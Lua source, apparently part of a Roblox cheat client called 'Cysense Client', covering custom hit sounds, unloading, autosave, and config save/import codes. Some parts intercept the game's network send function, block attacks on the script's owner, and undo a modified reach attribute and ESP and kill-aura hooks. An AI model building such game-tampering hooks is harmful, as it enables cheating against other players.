["Snow"]               = "rbxassetid://6455527632",
["Osu"]                = "rbxassetid://7149255551",
["TF2"]                = "rbxassetid://2868331684",
["Slime"]              = "rbxassetid://6916371803",
["Among Us"]           = "rbxassetid://5700183626",
["One"]                = "rbxassetid://7380502345",
["BulletDeflect"]      = "rbxassetid://1657157666",
["Default"]            = "rbxassetid://330595293",
["UwU"]                = "rbxassetid://8679659744",
["Cod"]                = "rbxassetid://160432334",
["Blood SFX"]          = "rbxassetid://8164951181",
["Blood Burst"]        = "rbxassetid://3781479909",
["Blood Hit"]          = "rbxassetid://429400881",
}
local names = {}
for name in pairs(HITSOUNDS) do table.insert(names, name) end
table.sort(names, function(a, b)
local la, lb = a:lower(), b:lower()
if la == lb then return a < b end
return la < lb
end)
local RANGED = {bow = true, crossbow = true, trident = true}
local H = {
alive = true, on = false, customOn = false, customWanted = false, selected = "Default",
customText = "", customId = nil, customTpl = nil, token = 0, last = 0,
templates = {}, recent = {}, lastJab = 0, lastRanged = 0,
wsOn = false, wsWanted = false, wsSelected = nil, wsTpl = nil, wsToken = 0, wsBusy = false,
}
K.sfh = H
local function say(text)
pcall(function() K.notifyFn("Hit Sounds", text) end)
end
pcall(function()
for _, object in ipairs(SoundServiceRef:GetChildren()) do
if object.Name == "CysenseHitSound" then object:Destroy() end
end
end)
local function makeTemplate(url)
local snd = Instance.new("Sound")
snd.Name = "CysenseHitSound"
snd.Volume = HIT_VOLUME
snd.Looped = false
snd.SoundId = url
snd.Parent = SoundServiceRef
return snd
end
local function builtinTemplate(name)
local url = HITSOUNDS[name]
if not url then return nil end
local tpl = H.templates[name]
if tpl and tpl.Parent then return tpl end
local ok, made = pcall(makeTemplate, url)
if not ok then return nil end
H.templates[name] = made
return made
end
local function playTemplate(tpl)
local ok, snd = pcall(function() return tpl:Clone() end)
if not ok or not snd then return end
snd.Volume = HIT_VOLUME
snd.Parent = SoundServiceRef
snd.Ended:Connect(function() pcall(function() snd:Destroy() end) end)
task.delay(8, function() pcall(function() snd:Destroy() end) end)
snd:Play()
end
local function preloadBuiltin(name)
local tpl = builtinTemplate(name)
if not tpl then return end
task.spawn(function()
local t0 = os.clock()
while H.alive and tpl.Parent and not tpl.IsLoaded and os.clock() - t0 < LOAD_TIMEOUT do task.wait(0.1) end
if H.alive and H.on and H.selected == name and tpl.Parent and not tpl.IsLoaded then
say(name .. " failed to load")
end
end)
end
local function parseId(text)
local s = tostring(text or ""):lower():gsub("%s+", "")
local fromLink = s:match("id=(%d+)")
if fromLink then s = fromLink end
s = (s:gsub("^rbxassetid://", ""))
if not s:match("^%d+$") or #s > 19 then return nil end
return s
end
local function dropCustom()
H.token = H.token + 1
H.customOn = false
H.customId = nil
local tpl = H.customTpl
H.customTpl = nil
if tpl then pcall(function() tpl:Destroy() end) end
end
local customToggle
local function rejectCustom(tok, text)
if tok ~= H.token then return end
H.customWanted = false
dropCustom()
say(text)
pcall(function() customToggle:Set(false) end)
end
local function activateCustom()
H.token = H.token + 1
local tok = H.token
local old = H.customTpl
H.customTpl, H.customOn, H.customId = nil, false, nil
if old then pcall(function() old:Destroy() end) end
if H.customText:gsub("%s+", "") == "" then
if K.cfgLoading then return end
rejectCustom(tok, "Enter an audio ID")
return
end
local id = parseId(H.customText)
if not id then rejectCustom(tok, "Invalid") return end
task.spawn(function()
local okInfo, info = pcall(function() return MarketplaceService:GetProductInfo(tonumber(id)) end)
if tok ~= H.token or not H.alive then return end
if okInfo and type(info) == "table" then
if info.AssetTypeId and info.AssetTypeId ~= 3 then rejectCustom(tok, "Invalid") return end
elseif not okInfo then
local code = tostring(info):match("HTTP (%d+)")
if code then rejectCustom(tok, "Failed to load, error " .. code) return end
end
local code, failed = nil, false
local conn = LogService.MessageOut:Connect(function(msg)
if type(msg) == "string" and msg:find("Failed to load sound", 1, true) and msg:find(id, 1, true) then
failed = true
code = msg:match("HTTP (%d+)") or (msg:find("not trusted", 1, true) and "403") or nil
end
end)
local okSnd, snd = pcall(makeTemplate, "rbxassetid://" .. id)
if not okSnd or not snd then
conn:Disconnect()
rejectCustom(tok, "Failed to load")
return
end
local t0 = os.clock()
while tok == H.token and H.alive and not failed and not (snd.IsLoaded and snd.TimeLength > 0) and os.clock() - t0 < LOAD_TIMEOUT do
task.wait(0.05)
end
conn:Disconnect()
if tok ~= H.token or not H.alive then pcall(function() snd:Destroy() end) return end
if failed or not (snd.IsLoaded and snd.TimeLength > 0) then
pcall(function() snd:Destroy() end)
rejectCustom(tok, code and ("Failed to load, error " .. code) or "Failed to load")
return
end
if snd.TimeLength >= MAX_CUSTOM_LENGTH then
pcall(function() snd:Destroy() end)
rejectCustom(tok, "Too long, max " .. MAX_CUSTOM_LENGTH .. " seconds")
return
end
if H.on then
pcall(function() snd:Destroy() end)
rejectCustom(tok, "Turn off the selected hit sound first")
return
end
H.customTpl, H.customId, H.customOn = snd, id, true
say("Custom hit sound ready")
end)
end
local wsToggle, wsDropdown
local function dropWs()
H.wsToken = H.wsToken + 1
H.wsOn = false
local tpl = H.wsTpl
H.wsTpl = nil
if tpl then pcall(function() tpl:Destroy() end) end
end
local function rejectWs(tok, text)
if tok ~= H.wsToken then return end
H.wsWanted = false
dropWs()
say(text)
if wsToggle then pcall(function() wsToggle:Set(false) end) end
end
local function activateWs()
H.wsToken = H.wsToken + 1
local tok = H.wsToken
local old = H.wsTpl
H.wsTpl, H.wsOn = nil, false
if old then pcall(function() old:Destroy() end) end
task.spawn(function()
local lib = K.songLib
local t0 = os.clock()
while tok == H.wsToken and H.alive and lib and not lib.ready and os.clock() - t0 < 20 do task.wait(0.1) end
while tok == H.wsToken and H.alive and K.loading and os.clock() - t0 < 25 do task.wait(0.05) end
if tok ~= H.wsToken or not H.alive then return end
local entry = lib and H.wsSelected and lib.hitByName[H.wsSelected] or nil
if not entry then
rejectWs(tok, (lib and lib.ready and #lib.hits == 0) and "No hit sounds in the folder" or "Select a hit sound first")
return
end
local asset = lib.asset(entry)
if not asset then rejectWs(tok, "Hit sound file not found") return end
local okSnd, snd = pcall(makeTemplate, asset)
if not okSnd or not snd then rejectWs(tok, "Failed to load") return end
local t1 = os.clock()
while tok == H.wsToken and H.alive and not (snd.IsLoaded and snd.TimeLength > 0) and os.clock() - t1 < LOAD_TIMEOUT do
task.wait(0.05)
end
if tok ~= H.wsToken or not H.alive then pcall(function() snd:Destroy() end) return end
if not (snd.IsLoaded and snd.TimeLength > 0) then
pcall(function() snd:Destroy() end)
rejectWs(tok, "Failed to load")
return
end
if snd.TimeLength > MAX_CUSTOM_LENGTH then
pcall(function() snd:Destroy() end)
rejectWs(tok, "Too long, max " .. MAX_CUSTOM_LENGTH .. " seconds, that file is a song")
return
end
if H.on or H.customOn or H.customWanted then
pcall(function() snd:Destroy() end)
rejectWs(tok, "Turn off the other hit sounds first")
return
end
H.wsTpl, H.wsOn = snd, true
say("Workspace hit sound ready")
end)
end
-- ===== hit detection =====
local function myEntityId()
local char = LP.Character
return char and char:GetAttribute("EntityId") or nil
end
local function findModel(id)
local list
local ok, res = pcall(function() return World.models() end)
if ok and type(res) == "table" then list = res end
if not list then
list = {}
for _, child in ipairs(workspace:GetChildren()) do
if child:IsA("Model") and child:GetAttribute("EntityId") ~= nil then table.insert(list, child) end
end
local gameWorld = workspace:FindFirstChild("GameWorld")
local dummies = gameWorld and gameWorld:FindFirstChild("Dummies")
if dummies then
for _, child in ipairs(dummies:GetChildren()) do
if child:GetAttribute("EntityId") ~= nil then table.insert(list, child) end
end
end
end
for _, model in ipairs(list) do
if model:GetAttribute("EntityId") == id then return model end
end
return nil
end
local function isPerson(model)
if not model then return false end
if Players:GetPlayerFromCharacter(model) then return true end
local parent = model.Parent
return parent ~= nil and parent.Name == "Dummies"
end
local function rangedSelected()
local ok, kind = pcall(function()
local selected = Hands.inv and Hands.inv.selected
local item = selected and hotbarAt(selected)
return item and kindOf(item) or nil
end)
return ok and kind ~= nil and RANGED[kind] == true
end
-- false = the hurt event names someone else as the attacker, true = it names you, nil = not stated
local function attackerFromPayload(payload, myId)
local known = false
for key, value in pairs(payload) do
if type(key) == "string" and key ~= "id" then
local k = key:lower()
if k:find("by", 1, true) or k:find("att", 1, true) or k:find("src", 1, true) or k:find("source", 1, true)
or k:find("from", 1, true) or k:find("cause", 1, true) or k:find("owner", 1, true)
or k:find("shoot", 1, true) or k:find("dealer", 1, true) or k:find("killer", 1, true) then
if value ~= nil and type(value) ~= "table" then
if (myId ~= nil and value == myId) or value == LP.UserId or value == LP.Name or value == LP.DisplayName then
return true
end
if type(value) == "number" or (type(value) == "string" and Players:FindFirstChild(value) ~= nil) then
known = true
end
end
end
end
end
if known then return false end
return nil
end
local function isMyHit(id, payload, model, myId)
local stated = attackerFromPayload(payload, myId)
if stated ~= nil then return stated end
local now = os.clock()
local at = H.recent[id]
if at and now - at <= ATTACK_WINDOW then return true end
local feet = nil
pcall(function() feet = World.feet(model) end)
local eye = Controller.eye()
if not (feet and eye) then return false end
if now - H.lastJab <= ATTACK_WINDOW and (feet - eye).Magnitude <= 7 then return true end
if rangedSelected() then H.lastRanged = now end
if now - H.lastRanged <= RANGED_WINDOW then
local height = 1.8
pcall(function() height = World.height(model) end)
local delta = (feet + Vector3.new(0, height * 0.5, 0)) - eye
local look = Controller.look()
if delta.Magnitude > 1e-3 and delta.Magnitude <= 150 and typeof(look) == "Vector3" then
local angle = math.deg(math.acos(math.clamp(delta.Unit:Dot(look.Unit), -1, 1)))
if angle <= RANGED_CONE then return true end
end
end
return false
end
local function onEvent(name, payload)
if name ~= "hurt" or not H.alive or type(payload) ~= "table" then return end
local tpl
if H.customOn and H.customTpl then
tpl = H.customTpl
elseif H.wsOn and H.wsTpl then
tpl = H.wsTpl
elseif H.on then
tpl = builtinTemplate(H.selected)
end
if not tpl then return end
local id = payload.id
if id == nil then return end
local myId = myEntityId()
if id == myId then return end
local model = findModel(id)
if not isPerson(model) then return end
if not isMyHit(id, payload, model, myId) then return end
local now = os.clock()
if now - H.last < MIN_GAP then return end
H.last = now
playTemplate(tpl)
end
local originalSend = Net.send
local function tap(message, ...)
if H.alive and type(message) == "table" then
local a = message.a
if a == "attack" and message.target ~= nil then
H.recent[message.target] = os.clock()
elseif a == "jab" then
H.lastJab = os.clock()
end
end
return originalSend(message, ...)
end
if type(originalSend) == "function" and pcall(function() Net.send = tap end) then
function K.sfhNetRestore()
if Net.send == tap then pcall(function() Net.send = originalSend end) end
end
else
Log("WARN", "hit sounds: attacks cannot be tracked")
end
task.spawn(function()
local gameShared = game:GetService("ReplicatedStorage"):WaitForChild("GameShared", 15)
local remotes = gameShared and gameShared:WaitForChild("Remotes", 15)
local event = remotes and remotes:WaitForChild("Event", 15)
if not event or not H.alive then
Log("WARN", "hit sounds: hurt event not found")
return
end
H.conn = event.OnClientEvent:Connect(function(name, payload)
pcall(onEvent, name, payload)
end)
end)
task.spawn(function()
while H.alive do
if rangedSelected() then H.lastRanged = os.clock() end
for id, at in pairs(H.recent) do
if os.clock() - at > 5 then H.recent[id] = nil end
end
task.wait(0.2)
end
end)
-- ===== GUI =====
local tab = K.soundifyTab
tab:Section({Title = "Hit Sounds"})
local selectedToggle
selectedToggle = tab:Toggle({
Title = "Hit Sounds",
Desc = "Plays the selected sound when you hit a player, with any weapon.",
Default = false,
Callback = function(state)
if state == true then
if H.customOn or H.customWanted then
H.on = false
say("Turn off the custom hit sound first")
pcall(function() selectedToggle:Set(false) end)
return
end
if H.wsOn or H.wsWanted then
H.on = false
say("Turn off the workspace hit sound first")
pcall(function() selectedToggle:Set(false) end)
return
end
H.on = true
preloadBuiltin(H.selected)
else
H.on = false
end
end,
})
tab:Dropdown({
Title = "Hit Sound",
Desc = "The sound to play on a hit.",
Values = names,
Value = "Default",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option and HITSOUNDS[option] then
H.selected = option
if H.on then preloadBuiltin(option) end
end
end,
})
customToggle = tab:Toggle({
Title = "Custom Hit Sound",
Desc = "Plays your own audio ID on a hit. Must be under 4 seconds, and the selected hit sound must be off.",
Default = false,
Callback = function(state)
if state == true then
if H.on then
say("Turn off the selected hit sound first")
pcall(function() customToggle:Set(false) end)
return
end
if H.wsOn or H.wsWanted then
say("Turn off the workspace hit sound first")
pcall(function() customToggle:Set(false) end)
return
end
H.customWanted = true
activateCustom()
else
H.customWanted = false
dropCustom()
end
end,
})
tab:Input({
Title = "Custom Hit Sound ID",
Desc = "The audio ID of the hit sound.",
Placeholder = "Audio ID",
Value = "",
Callback = function(text)
text = tostring(text or "")
if text == H.customText then return end
H.customText = text
if H.customOn or H.customWanted then activateCustom() end
end,
})
tab:Section({Title = "Workspace Hit Sounds"})
wsToggle = tab:Toggle({
Title = "Custom Workspace Hit Sound",
Desc = "Plays the selected file from the Custom soundify songs folder on a hit. The other hit sounds must be off.",
Default = false,
Callback = function(state)
if state == true then
if H.on then
say("Turn off the selected hit sound first")
if wsToggle then pcall(function() wsToggle:Set(false) end) end
return
end
if H.customOn or H.customWanted then
say("Turn off the custom hit sound first")
if wsToggle then pcall(function() wsToggle:Set(false) end) end
return
end
H.wsWanted = true
activateWs()
else
H.wsWanted = false
dropWs()
end
end,
})
local function hitValues()
local lib = K.songLib
if lib then return lib.hitNames() end
return {"No hit sounds found"}
end
wsDropdown = tab:Dropdown({
Title = "Select Custom Hit Sound",
Desc = "Files in the Custom soundify songs folder that are 4 seconds or less. Longer files are songs and only show in the Music Player.",
Values = hitValues(),
Value = hitValues()[1],
Callback = function(option)
if type(option) == "table" then option = option[1] end
if H.wsBusy or type(option) ~= "string" then return end
local lib = K.songLib
if lib and option == lib.noneHit then option = nil end
if option == H.wsSelected then return end
H.wsSelected = option
if H.wsOn or H.wsWanted then activateWs() end
end,
})
tab:Button({
Title = "Rescan Hit Sound Folder",
Desc = "Reloads the file list after you add or remove files.",
Icon = "refresh-cw",
Callback = function()
if K.songLib then K.songLib.scan(true) end
end,
})
if K.songLib then
K.songLib.onChange(function()
local lib = K.songLib
H.wsBusy = true
pcall(function() wsDropdown:Refresh(lib.hitNames()) end)
if not (H.wsSelected and lib.hitByName[H.wsSelected]) then
local gone = H.wsSelected ~= nil
H.wsSelected = lib.hits[1] and lib.hits[1].display or nil
if gone and H.wsOn then rejectWs(H.wsToken, "The selected hit sound was removed") end
end
pcall(function() wsDropdown:Select(H.wsSelected or lib.noneHit) end)
H.wsBusy = false
end)
end
function K.soundifyHitUnload()
H.alive = false
if H.conn then pcall(function() H.conn:Disconnect() end) end
dropCustom()
for _, tpl in pairs(H.templates) do pcall(function() tpl:Destroy() end) end
H.templates = {}
dropWs()
if K.sfhNetRestore then pcall(K.sfhNetRestore) end
end
Log("INFO", "feature registered: Hit Sounds")
end)
if not K.sfhOk then Log("ERROR", "hit sounds failed: " .. tostring(K.sfhErr)) end
if K.songLib then K.songLib.scan() end

unloadCysense = function()
if K.autosaveSave then pcall(K.autosaveSave) end
K.prof.alive = false
if K.profRestore then pcall(K.profRestore) end
for _, conn in ipairs(connections) do pcall(function() conn:Disconnect() end) end
connections = {}
for _, list in ipairs({Controller.beforeTick, Controller.onTick}) do
for i = #list, 1, -1 do
if K.ourTicks[list[i]] or list[i] == onPostTick then table.remove(list, i) end
end
end
if xbowJob then pcall(finishXbow, xbowJob) end
if shieldJob then pcall(finishShield, shieldJob) end
if gapJob then pcall(finishGap, gapJob) end
if clutchJob then pcall(finishClutch, clutchJob) end
if webJob then pcall(finishWeb, webJob) end
if maceJob then pcall(K.finishMace, maceJob) end
if pearlJob then pcall(finishPearl, pearlJob) end
K.autoPotionOn = false
K.potionJob = nil
if K.elyStop then pcall(K.elyStop) end
if K.tmStop then pcall(K.tmStop, nil, true) end
if K.spearStop then pcall(K.spearStop, nil, true) end
if K.skinsStop then pcall(K.skinsStop) end
if K.potionGui then pcall(function() K.potionGui:Destroy() end) end
if K.espUnload then pcall(K.espUnload) end
if K.soundifyUnload then pcall(K.soundifyUnload) end
if K.soundifyHitUnload then pcall(K.soundifyHitUnload) end
if K.songLibUnload then pcall(K.songLibUnload) end
if K.awUnload then pcall(K.awUnload) end
if K.antiInvisUnload then pcall(K.antiInvisUnload) end
if K.macroUnload then pcall(K.macroUnload) end
if K.respawnUnload then pcall(K.respawnUnload) end
if K.ownerGuardOriginal then pcall(function() Net.send = K.ownerGuardOriginal end) end
if K.sfhNetRestore then pcall(K.sfhNetRestore) end
if K.kaNetRestore then pcall(K.kaNetRestore) end
if K.infUnload then pcall(K.infUnload) end
pcall(onPostTick)
K.captureId = nil
for _, cart in pairs(carts) do
if cart.gui then pcall(function() cart.gui:Destroy() end) end
end
if K.akRestore then pcall(K.akRestore) end
if K.pickRestore then pcall(K.pickRestore) end
pcall(function() LP:SetAttribute("CreatorReach", K.origCreatorReach) end)
if env.CysenseClientCleanup then pcall(env.CysenseClientCleanup) end
pcall(function() Window:Destroy() end)
env.CysenseClientUnload = nil
end
env.CysenseClientUnload = unloadCysense


function K.autosaveCollect()
local data = {ui = {}, pos = {}, potions = {}}
for potionType, on in pairs(K.potionPick or {}) do data.potions[potionType] = on == true end
for key, entry in pairs(K.ui) do
local v = entry.value
if v ~= nil and type(v) ~= "table" and type(v) ~= "function" then data.ui[key] = v end
end
for name, reg in pairs(K.floatReg) do
local pos = reg.btn.Position
data.pos[name] = {pos.X.Scale, pos.X.Offset, pos.Y.Scale, pos.Y.Offset}
end
data.keys = {}
for id, key in pairs(K.keys) do data.keys[id] = key.Name end
return data
end

function K.autosaveSignature(data)
local parts = {}
for key, v in pairs(data.ui) do table.insert(parts, key .. "=" .. tostring(v)) end
for name, p in pairs(data.pos) do table.insert(parts, name .. "@" .. table.concat(p, ",")) end
for id, keyName in pairs(data.keys or {}) do table.insert(parts, "key:" .. id .. "=" .. keyName) end
for potionType, on in pairs(data.potions or {}) do table.insert(parts, "potion:" .. potionType .. "=" .. tostring(on)) end
table.sort(parts)
return table.concat(parts, "|")
end

function K.autosaveSave()
if K.cfg and K.cfg.autosave == false then return end
local data = K.autosaveCollect()
local sig = K.autosaveSignature(data)
if sig == K.autosaveLastSig then return end
saveToFile("autosave", data)
K.autosaveLastSig = sig
K.autosaveDirty = false
end

function K.autosaveLoad()
local data = loadFromFile("autosave")
if type(data) ~= "table" then return end
for key, value in pairs(data.ui or {}) do
local entry = K.ui[key]
if entry and entry.el then
entry.value = value
pcall(function()
if entry.kind == "Dropdown" then entry.el:Select(value) else entry.el:Set(value) end
end)
if entry.cb then pcall(entry.cb, value) end
end
end
if type(data.potions) == "table" and K.potionPick then
local labels = {}
for label, potionType in pairs(K.POTION_LABELS) do
local on = data.potions[potionType] == true
K.potionPick[potionType] = on
if on then table.insert(labels, label) end
end
if K.potionDropdown then pcall(function() K.potionDropdown:Select(labels) end) end
end
for name, p in pairs(data.pos or {}) do
local reg = K.floatReg[name]
if reg and type(p) == "table" and #p == 4 then
reg.btn.Position = UDim2.new(p[1], p[2], p[3], p[4])
end
end
for id, keyName in pairs(data.keys or {}) do
local okKey, code = pcall(function() return Enum.KeyCode[keyName] end)
if okKey and code and carts[id] then K.keys[id] = code end
end
K.autosaveLastSig = K.autosaveSignature(K.autosaveCollect())
K.autosaveDirty = false
end




do
local function ownerPlayer()
for _, player in ipairs(Players:GetPlayers()) do
if IsOwnerPlayer(player) then return player end
end
return nil
end

if not K.iAmOwner and type(Net.send) == "function" then
local originalSend = Net.send
local setOk = pcall(function()
Net.send = function(message, ...)
if type(message) == "table" then
if message.a == "attack" then
local owner = ownerPlayer()
local id = owner and owner.Character and owner.Character:GetAttribute("EntityId")
if id ~= nil and message.target == id then return end
elseif message.a == "jab" then
local owner = ownerPlayer()
local pos = owner and charPos(owner.Character)
local state = Controller.state
if pos and state and state.pos and BLOCK then
local offset = pos / BLOCK - state.pos
if offset.Magnitude < 6 and offset.Unit:Dot(Controller.look()) > 0.5 then return end
end
end
end
return originalSend(message, ...)
end
end)
if setOk then
K.ownerGuardOriginal = originalSend
Log("INFO", "owner protection active")
else
Log("WARN", "owner protection could not be installed")
end
end
end




K.cfg = {autosave = true, autoload = nil, configs = {}}
K.cfgSelected = nil
K.cfgActive = nil
K.cfgNameText = ""
K.cfgImportText = ""
K.cfgLoading = false
K.cfgUIBusy = false
K.cfgUIReady = false

do
local stored = loadFromFile("configs")
if type(stored) == "table" then
K.cfg.autosave = stored.autosave ~= false
K.cfg.autoload = type(stored.autoload) == "string" and stored.autoload or nil
if type(stored.configs) == "table" then K.cfg.configs = stored.configs end
end

local ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local DECODE = {}
for i = 1, #ALPHABET do DECODE[ALPHABET:byte(i)] = i - 1 end

local function b64encode(data)
local out = {}
for i = 1, #data, 3 do
local a, b, c = data:byte(i, i + 2)
local n = a * 65536 + (b or 0) * 256 + (c or 0)
local c1 = math.floor(n / 262144) % 64
local c2 = math.floor(n / 4096) % 64
local c3 = math.floor(n / 64) % 64
local c4 = n % 64
out[#out + 1] = ALPHABET:sub(c1 + 1, c1 + 1) .. ALPHABET:sub(c2 + 1, c2 + 1)
.. (b and ALPHABET:sub(c3 + 1, c3 + 1) or "=") .. (c and ALPHABET:sub(c4 + 1, c4 + 1) or "=")
end
return table.concat(out)
end

local function b64decode(text)
text = text:gsub("[^%w%+/=]", "")
local out = {}
for i = 1, #text, 4 do
local a, b, c, d = text:byte(i, i + 3)
local n1, n2 = DECODE[a or 0], DECODE[b or 0]
if not n1 or not n2 then return nil end
local n3 = (c and c ~= 61) and DECODE[c] or nil
local n4 = (d and d ~= 61) and DECODE[d] or nil
local n = n1 * 262144 + n2 * 4096 + (n3 or 0) * 64 + (n4 or 0)
out[#out + 1] = string.char(math.floor(n / 65536) % 256)
if n3 then out[#out + 1] = string.char(math.floor(n / 256) % 256) end
if n4 then out[#out + 1] = string.char(n % 256) end
end
return table.concat(out)
end

local function say(text)
notify("Script Config", text)
end

local function cfgSave()
saveToFile("configs", K.cfg)
end

local function normalize(value)
if type(value) == "number" then return string.format("%.4f", value) end
return tostring(value)
end

local function cfgSnapshot()
local collected = K.autosaveCollect()
return {ui = collected.ui, potions = collected.potions}
end


local function cfgSignature(snap)
local parts = {}
for key, value in pairs(snap.ui or {}) do
if K.ui[key] then table.insert(parts, key .. "=" .. normalize(value)) end
end
for _, potionType in ipairs(K.POTION_ORDER) do
local on = snap.potions and snap.potions[potionType] == true
table.insert(parts, "potion:" .. potionType .. "=" .. tostring(on))
end
table.sort(parts)
return table.concat(parts, "|")
end

local function cfgNames()
local names = {}
for name in pairs(K.cfg.configs) do table.insert(names, name) end
table.sort(names, function(a, b) return a:lower() < b:lower() end)
return names
end

local function findName(name)
for existing in pairs(K.cfg.configs) do
if existing:lower() == name:lower() then return existing end
end
return nil
end

local function findBySignature(sig, except)
for name, saved in pairs(K.cfg.configs) do
if name ~= except and cfgSignature(saved) == sig then return name end
end
return nil
end

local function cleanName(text)
text = tostring(text or "")
text = text:gsub("^%s+", "")
text = text:gsub("%s+$", "")
if text == "" then return nil, "Type a name for the config first (Save Config Name)." end
if #text > 24 then return nil, "That name is too long, use 24 characters or fewer." end
if text:find("[^%w _%-]") then return nil, "Use only letters, numbers, spaces, - and _ in the name." end
return text
end

local function refreshConfigUi()
K.cfgUIBusy = true
if K.cfgDropdown then
pcall(function() K.cfgDropdown:Refresh(cfgNames()) end)
pcall(function() K.cfgDropdown:Select(K.cfgSelected) end)
end
if K.cfgAutoloadEl then
pcall(function() K.cfgAutoloadEl:SetDesc(K.cfg.autoload or "None") end)
end
K.cfgUIBusy = false
end

local function cfgApply(snap)
local wasLoading = K.loading
K.cfgLoading = true
K.loading = true
for key, value in pairs(snap.ui or {}) do
local entry = K.ui[key]
if entry and entry.el then
entry.value = value
pcall(function()
if entry.kind == "Dropdown" then entry.el:Select(value) else entry.el:Set(value) end
end)
if entry.cb then pcall(entry.cb, value) end
end
end
local labels = {}
for label, potionType in pairs(K.POTION_LABELS) do
local on = snap.potions and snap.potions[potionType] == true
K.potionPick[potionType] = on
if on then table.insert(labels, label) end
end
if K.potionDropdown then pcall(function() K.potionDropdown:Select(labels) end) end
K.loading = wasLoading
K.cfgLoading = false
K.refreshCarts()
K.autosaveDirty = true
end

local function cfgEncode(snap, name)
return "CYS1:" .. b64encode(HS:JSONEncode({v = 1, n = name, ui = snap.ui, potions = snap.potions}))
end

local function cfgDecode(text)
text = tostring(text or "")
text = text:gsub("%s", "")
local body = text:match("^CYS1:(.+)$")
if not body then return nil, "That is not a Cysense config code. A code starts with CYS1:" end
local json = b64decode(body)
if not json then return nil, "The config code is damaged: it is cut off or has wrong characters." end
local ok, data = pcall(HS.JSONDecode, HS, json)
if not ok or type(data) ~= "table" or data.v ~= 1 or type(data.ui) ~= "table" then
return nil, "The config code is damaged or comes from another version."
end
local snap = {ui = {}, potions = {}}
for key, value in pairs(data.ui) do
local kind = type(value)
if K.ui[key] and (kind == "boolean" or kind == "number" or kind == "string") then snap.ui[key] = value end
end
for _, potionType in ipairs(K.POTION_ORDER) do
snap.potions[potionType] = type(data.potions) == "table" and data.potions[potionType] == true
end
return snap, type(data.n) == "string" and data.n or nil
end


K.cfgOnChange = function()
if K.cfgLoading or K.loading or not K.cfgActive then return end
local saved = K.cfg.configs[K.cfgActive]
if not saved then
K.cfgActive = nil
return
end
if cfgSignature(cfgSnapshot()) ~= cfgSignature(saved) then
K.cfgActive = nil
K.cfgSelected = nil
refreshConfigUi()
end
end

local function requireSelected()
local name = K.cfgSelected
if not name or not K.cfg.configs[name] then
say("Select a saved config in Saved Configs first.")
return nil
end
return name
end

local function actionSave()
local name, problem = cleanName(K.cfgNameText)
if not name then say(problem) return end
if findName(name) then
say('A config named "' .. findName(name) .. '" already exists. Pick another name, or select it and use Overwrite Selected Config.')
return
end
local snap = cfgSnapshot()
local same = findBySignature(cfgSignature(snap))
if same then
say('You already have a config with the same features ("' .. same .. '"). Change a setting first, or load that one.')
return
end
K.cfg.configs[name] = {ui = snap.ui, potions = snap.potions, saved = os.time()}
cfgSave()
K.cfgActive = name
K.cfgSelected = name
refreshConfigUi()
say('Saved config "' .. name .. '".')
end

local function actionCode()
local snap = cfgSnapshot()
local code = cfgEncode(snap, K.cfgActive or select(1, cleanName(K.cfgNameText)))
if type(setclipboard) == "function" and pcall(setclipboard, code) then
say("Config code copied to your clipboard.")
else
if K.cfgImportEl then pcall(function() K.cfgImportEl:Set(code) end) end
K.cfgImportText = code
say("This executor cannot use the clipboard. The code was put in the Import Config box, copy it from there.")
end
end

local function actionLoad()
local name = requireSelected()
if not name then return end
local saved = K.cfg.configs[name]
if cfgSignature(cfgSnapshot()) == cfgSignature(saved) then
K.cfgActive = name
say('"' .. name .. '" is already loaded.')
return
end
cfgApply(saved)
K.cfgActive = name
say('Loaded config "' .. name .. '".')
end

local function actionOverwrite()
local name = requireSelected()
if not name then return end
local snap = cfgSnapshot()
local sig = cfgSignature(snap)
if sig == cfgSignature(K.cfg.configs[name]) then
say('Nothing changed: your current features are the same as "' .. name .. '". Change something first, then overwrite.')
return
end
local other = findBySignature(sig, name)
if other then
say('Those features are already saved in "' .. other .. '". Select that config instead.')
return
end
K.cfg.configs[name] = {ui = snap.ui, potions = snap.potions, saved = os.time()}
cfgSave()
K.cfgActive = name
say('Config "' .. name .. '" now holds your current features.')
end

local function actionAutoload()
local name = requireSelected()
if not name then return end
if K.cfg.autoload == name then
K.cfg.autoload = nil
cfgSave()
refreshConfigUi()
say('Autoload turned off. "' .. name .. '" will no longer load by itself.')
return
end
K.cfg.autoload = name
cfgSave()
refreshConfigUi()
say('"' .. name .. '" will load automatically every time you start Cysense Client.')
end

local function actionImport()
local snap, extra = cfgDecode(K.cfgImportText)
if not snap then say(extra) return end
local name, problem = cleanName(K.cfgNameText)
local typed = name ~= nil
if not name then
name = select(1, cleanName(extra)) or "Imported"
end
if typed and findName(name) then
say('A config named "' .. findName(name) .. '" already exists. Change Save Config Name and try again.')
return
end
local same = findBySignature(cfgSignature(snap))
if same then
say('You already have a config with the same features ("' .. same .. '"), so nothing was saved.')
return
end
local base, number = name, 1
while findName(name) do
number = number + 1
name = base .. " " .. number
end
K.cfg.configs[name] = {ui = snap.ui, potions = snap.potions, saved = os.time()}
cfgSave()
K.cfgSelected = name
refreshConfigUi()
say('Imported config saved as "' .. name .. '". Press Load Selected Config to use it.')
end

K.configTab:Section({ Title = "Script Config" })

K.configTab:Toggle({
Title = "Config Autosave",
Desc = "Saves your settings automatically while you play and restores them the next time you start.",
Default = K.cfg.autosave,
NoSave = true,
Callback = function(val)
if not K.cfgUIReady then return end
K.cfg.autosave = val and true or false
cfgSave()
if K.cfg.autosave then
pcall(K.autosaveSave)
say("Autosave is on.")
else
say("Autosave is off. Your changes are not saved until you turn it on.")
end
end,
})

K.cfgDropdown = K.configTab:Dropdown({
Title = "Saved Configs",
Desc = "Pick the config the buttons below work on.",
Values = cfgNames(),
Value = K.cfgSelected,
AllowNone = true,
NoSave = true,
Callback = function(option)
if K.cfgUIBusy or not K.cfgUIReady then return end
if type(option) == "table" then option = option[1] end
K.cfgSelected = (option and K.cfg.configs[option]) and option or nil
end,
})

K.configTab:Input({
Title = "Save Config Name",
Desc = "The name the next saved or imported config gets.",
Placeholder = "Config name",
Value = "",
NoSave = true,
Callback = function(text) K.cfgNameText = tostring(text or "") end,
})

K.configTab:Button({ Title = "Save Config", Desc = "Saves your current settings under that name.", Icon = "save", Callback = actionSave })
K.configTab:Button({ Title = "Save Config Code", Desc = "Copies a code of your current settings that you can share.", Icon = "copy", Callback = actionCode })
K.configTab:Button({ Title = "Load Selected Config", Desc = "Applies the selected config.", Icon = "download", Callback = actionLoad })
